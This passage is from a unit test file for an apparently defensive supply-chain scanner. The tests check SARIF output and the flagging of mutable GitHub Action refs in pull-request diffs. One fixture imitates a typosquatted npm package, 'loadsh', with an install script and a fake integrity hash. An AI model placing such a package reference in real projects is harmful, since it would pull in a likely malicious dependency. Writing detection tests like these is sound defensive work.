                version: '4.17.21',
                resolved: 'https://registry.npmjs.org/loadsh/-/loadsh-4.17.21.tgz',
                integrity: 'sha512-typo==',
                hasInstallScript: true,
              },
            },
          }),
        },
      ],
    });

    const sarif = intentDriftToSarif(report);
    expect(sarif.$schema).toBe(SARIF_SCHEMA_URI);
    expect(sarif.version).toBe(SARIF_VERSION);
    expect(sarif.runs).toHaveLength(1);
    expect(sarif.runs[0].tool.driver.rules).toHaveLength(INTENT_DRIFT_RULE_CATALOG.length);
    expect(sarif.runs[0].results.length).toBeGreaterThanOrEqual(2);

    const allRuleTags = new Set(
      sarif.runs[0].tool.driver.rules.flatMap((rule) => [...rule.properties.tags])
    );
    expect(allRuleTags.has('CWE-506')).toBe(true);
    expect(allRuleTags.has('CWE-829')).toBe(true);
    expect(allRuleTags.has('CWE-1357')).toBe(true);

    // Every result maps cleanly to its ruleIndex and carries a deterministic fingerprint.
    for (const res of sarif.runs[0].results) {
      expect(sarif.runs[0].tool.driver.rules[res.ruleIndex]?.id).toBe(res.ruleId);
      expect(res.partialFingerprints.primaryLocationLineHash).toMatch(/^[0-9a-f]{32}$/);
      expect(res.locations[0].physicalLocation.artifactLocation.uri).toBe('package-lock.json');
    }

    // Verified directly against Panoptes's own intake container reader!
    const container = readReportContainer(JSON.stringify(sarif));
    expect('error' in container).toBe(false);
    if (!('error' in container)) {
      expect(container.format).toBe('sarif');
    }
  });

  it('scans PR lockfile and workflow diffs cleanly with zero false positives on legitimate PRs', () => {
    const shaOld = 'a'.repeat(40);
    const shaNew = 'b'.repeat(40);
    const afterWorkflow = [
      'name: Verify',
      'jobs:',
      '  test:',
      '    steps:',
      `      - uses: actions/checkout@${shaNew} # v4.1.2`,
      '      - uses: thirdparty/tool@main',
    ].join('\n');
    const workflowPatch = [
      '@@ -4,2 +4,3 @@',
      '     steps:',
      `-      - uses: actions/checkout@${shaOld} # v4.1.1`,
      `+      - uses: actions/checkout@${shaNew} # v4.1.2`,
      '+      - uses: thirdparty/tool@main',
    ].join('\n');

    const prReport = scanPullIntentDrift({
      files: [
        {
          path: '.github/workflows/verify.yml',
          status: 'modified',
          patch: workflowPatch,
          afterText: afterWorkflow,
        },
      ],
    });
    // Clean SHA bump on actions/checkout (# v4.1.1 -> # v4.1.2) produces 0 findings;
    // newly added mutable @main action is flagged!
    expect(prReport.findings).toHaveLength(1);
    expect(prReport.findings[0]?.ruleId).toBe('intent-drift-action-floating-or-retargeted');
    expect(prReport.findings[0]?.package).toBe('thirdparty/tool');
    expect(prReport.findings[0]?.severity).toBe('critical');

    // Clean PR bumping lodash with canonical metadata -> 0 findings!
    const cleanPr = scanPullIntentDrift({
      files: [
        {
          path: 'package-lock.json',
          status: 'modified',
          patch: null,
          afterText: JSON.stringify({
            name: 'app',
            lockfileVersion: 3,
            packages: {
              '': { name: 'app', dependencies: { lodash: '^4.17.21' } },
              'node_modules/lodash': { version: '4.17.21', license: 'MIT' },
            },
          }),
        },
      ],
      baseInventory: [
        {
          ecosystem: 'npm',
          package: 'lodash',
          version: '4.17.20',
          sourcePath: 'package-lock.json',
        },
      ],
    });
    expect(cleanPr.findings).toEqual([]);
  });
});
